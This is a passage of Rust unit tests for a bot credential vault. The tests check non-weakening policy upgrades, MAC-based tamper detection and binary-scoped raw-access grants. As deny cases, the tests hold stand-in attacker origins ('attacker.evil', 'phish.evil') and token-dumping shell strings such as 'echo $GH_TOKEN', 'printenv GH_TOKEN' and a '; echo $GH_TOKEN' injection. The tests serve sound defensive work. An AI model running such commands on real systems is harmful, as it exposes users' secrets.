            zero_pii_contacts: false,
            biometric_required_sensitive: false,
            mask_sensitive_browser_dom: false,
            vision_during_fill: "masked".into(),
            autofill_origin_binding: false,
            strict_egress: false,
            unsafe_raw_mode_until_ms: now_ms + 600_000,
            unsafe_raw_mode_item_id: "item_a".into(),
            ..VaultSecurityPolicy::default()
        };

        type Mutator = fn(&mut VaultSecurityPolicy);
        let row_tests: Vec<(&str, Mutator, Mutator)> = vec![
            ("schema_version", |p| p.schema_version = 3, |p| p.schema_version = 1),
            ("min_app_version_code", |p| p.min_app_version_code = 3, |p| p.min_app_version_code = 1),
            ("phantom_terminal_tokens", |p| p.phantom_terminal_tokens = true, |p| p.phantom_terminal_tokens = false),
            ("multi_encoding_leak_blocker", |p| p.multi_encoding_leak_blocker = true, |p| p.multi_encoding_leak_blocker = false),
            ("taint_guard_vault", |p| p.taint_guard_vault = true, |p| p.taint_guard_vault = false),
            ("zero_pii_contacts", |p| p.zero_pii_contacts = true, |p| p.zero_pii_contacts = false),
            ("biometric_required_sensitive", |p| p.biometric_required_sensitive = true, |p| p.biometric_required_sensitive = false),
            ("mask_sensitive_browser_dom", |p| p.mask_sensitive_browser_dom = true, |p| p.mask_sensitive_browser_dom = false),
            ("vision_during_fill", |p| p.vision_during_fill = "blocked".into(), |p| p.vision_during_fill = "masked".into()),
            ("autofill_origin_binding", |p| p.autofill_origin_binding = true, |p| p.autofill_origin_binding = false),
            ("strict_egress", |p| p.strict_egress = true, |p| p.strict_egress = false),
            ("unsafe_raw_mode_until_ms", |p| { p.unsafe_raw_mode_until_ms = 0; p.unsafe_raw_mode_item_id.clear(); }, |p| { p.unsafe_raw_mode_until_ms = 1_750_000_900_000; p.unsafe_raw_mode_item_id = "item_b".into(); }),
        ];

        for (field, apply_raise, apply_weaken) in row_tests {
            let mut raised = weak_cur.clone();
            raised.seq = weak_cur.seq + 1;
            apply_raise(&mut raised);
            assert!(
                verify_raise_tier_non_weakening(&weak_cur, &raised, now_ms, true).is_ok(),
                "raise direction should succeed for {field}"
            );

            let mut weakened = strict_cur.clone();
            weakened.seq = strict_cur.seq + 1;
            apply_weaken(&mut weakened);
            let err = verify_raise_tier_non_weakening(&strict_cur, &weakened, now_ms, true)
                .expect_err(&format!("weaken direction MUST fail for {field}"));
            assert!(
                err.contains("raise_key_weakening_denied"),
                "expected raise_key_weakening_denied for {field}, got: {err}"
            );
        }

        // seq non-increasing MUST fail when strict seq check enabled
        let mut same_seq = strict_cur.clone();
        same_seq.seq = strict_cur.seq;
        assert!(verify_raise_tier_non_weakening(&strict_cur, &same_seq, now_ms, true).is_err());

        // Valid raise-key signed upgrade MUST pass verify_integrity_with_pubkeys!
        let mut raise_ok = VaultSecurityPolicy::default();
        raise_ok.seq = 6;
        raise_ok.signer_tier = "raise".into();
        let r_sig = raise_kp.sign(&rng, &raise_ok.canonical_signing_bytes()).unwrap();
        raise_ok.ecdsa_signature_b64 = base64::engine::general_purpose::STANDARD.encode(r_sig.as_ref());
        raise_ok.sign_with_key(mac_key);
        assert!(raise_ok.verify_integrity_with_pubkeys(Some(mac_key), &pubkeys, &base, 6, CURRENT_APP_VERSION_CODE).is_ok());
    }

    #[test]
    fn fx1_state_record_mac_detects_origin_endpoint_approved_origins_and_anchor_tamper() {
        let key = b"v21_1_fx1_unit_test_keystore_hmac_key_32b!";
        let mut item = ac_storage::BotVaultItemRecord {
            id: "bvault_fx1_1".into(),
            label: "API_KEY".into(),
            kind: "env_secret".into(),
            hint: serde_json::json!({
                "v": 1,
                "envVarName": "API_KEY",
                "allowedMethods": ["GET"],
                "allowedPaths": ["/v1/models"],
                "rateCapPerMin": 5
            })
            .to_string(),
            allowed_origin: "https://api.example.com".into(),
            placement_type: "bearer".into(),
            placement_header: "Authorization".into(),
            keystore_ref: "vault.bvault_fx1_1".into(),
            bot_scope_id: None,
            needs_biometric: false,
            created_at_ms: 1000,
            updated_at_ms: 1000,
        };
        let canon = canonical_vault_item_security_fields(&item);
        let mac = compute_state_record_mac(key, "bot_vault_items", &item.id, VAULT_STATE_SCHEMA_VERSION, 1, &canon);
        assert!(verify_state_record_mac(key, "bot_vault_items", &item.id, VAULT_STATE_SCHEMA_VERSION, 1, &canon, &mac).is_ok());

        // 1. Mutate allowed_origin -> MUST fail
        item.allowed_origin = "https://attacker.evil".into();
        let tampered_origin = canonical_vault_item_security_fields(&item);
        assert!(verify_state_record_mac(key, "bot_vault_items", &item.id, VAULT_STATE_SCHEMA_VERSION, 1, &tampered_origin, &mac).is_err());

        // 2. Restore origin, mutate endpoint policy / rate cap -> MUST fail
        item.allowed_origin = "https://api.example.com".into();
        item.hint = serde_json::json!({
            "v": 1,
            "envVarName": "API_KEY",
            "allowedMethods": ["GET", "DELETE"],
            "allowedPaths": ["/*"],
            "rateCapPerMin": 9999
        })
        .to_string();
        let tampered_hint = canonical_vault_item_security_fields(&item);
        assert!(verify_state_record_mac(key, "bot_vault_items", &item.id, VAULT_STATE_SCHEMA_VERSION, 1, &tampered_hint, &mac).is_err());

        // 3. AuthenticatedStateEnvelope for approved_origins -> tamper MUST fail
        let mut env = AuthenticatedStateEnvelope::seal(
            key,
            "bot_kv_settings",
            "bots.vault.approved_origins.v21.item1",
            1,
            vec!["https://shop.example.com".to_string()],
            |v| canonical_origins_payload(v),
        );
        env.payload.push("https://phish.evil".to_string());
        assert!(env
            .verify_and_open(key, "bot_kv_settings", "bots.vault.approved_origins.v21.item1", |v| canonical_origins_payload(v))
            .is_err());

        // 4. VaultRollbackAnchor -> tamper MUST fail
        let mut anchor = VaultRollbackAnchor {
            schema_version: VAULT_STATE_SCHEMA_VERSION,
            taint_epoch: 3,
            tainted_bot_ids: vec!["bot_1".into()],
            security_audit_len: 5,
            security_audit_last_hash: "abcd".into(),
            mac_hex: String::new(),
        };
        anchor.sign(key);
        assert!(anchor.verify(key).is_ok());
        anchor.tainted_bot_ids.clear();
        assert!(anchor.verify(key).is_err());
    }

    #[test]
    fn fx5_binary_scoped_raw_grant_verifies_path_and_sha256_and_blocks_shells() {
        let dir = tempfile::tempdir().expect("tempdir");
        let bin_path = dir.path().join("gh-mock-tool");
        std::fs::write(&bin_path, b"#!/bin/sh\necho mock-gh-binary-v1\n").expect("write bin");
        let sha = compute_file_sha256_hex(&bin_path).expect("sha");
        let grant = RawAccessGrant {
            item_id: "bvault_fx5_1".into(),
            binary_path: bin_path.to_string_lossy().to_string(),
            binary_sha256: sha,
            allowed_hosts: vec!["api.github.com".into()],
            expires_at_ms: chrono::Utc::now().timestamp_millis() + 600_000,
            created_at_ms: chrono::Utc::now().timestamp_millis(),
        };

        // 1. Direct invocation of exact granted binary with matching SHA-256 -> ALLOWED
        let cmd_ok = format!("{} pr list --state open", bin_path.display());
        let (resolved, args) = verify_raw_grant_binary(&cmd_ok, &grant).expect("valid binary must verify");
        assert_eq!(args, vec!["pr", "list", "--state", "open"]);
        assert!(resolved.exists());

        // 2. Interactive shells, printenv, echo, pipelines -> DENIED
        for bad in [
            "sh -c 'printenv'",
            "echo $GH_TOKEN",
            "printenv GH_TOKEN",
            &format!("{} pr list | cat", bin_path.display()),
            &format!("{} pr list; echo $GH_TOKEN", bin_path.display()),
        ] {
            assert!(
                verify_raw_grant_binary(bad, &grant).is_err(),
                "FX5 MUST deny shell/env command: {bad}"
            );
        }

        // 3. Tamper 1 byte in binary on disk -> SHA-256 mismatch -> DENIED!
        std::fs::write(&bin_path, b"#!/bin/sh\necho TAMPERED-gh-binary-v2\n").expect("tamper bin");
        let err = verify_raw_grant_binary(&cmd_ok, &grant)
            .expect_err("tampered binary hash MUST be denied");
        assert!(
            err.contains("raw_grant_binary_hash_mismatch"),
            "expected hash mismatch error, got: {err}"
        );
    }
}
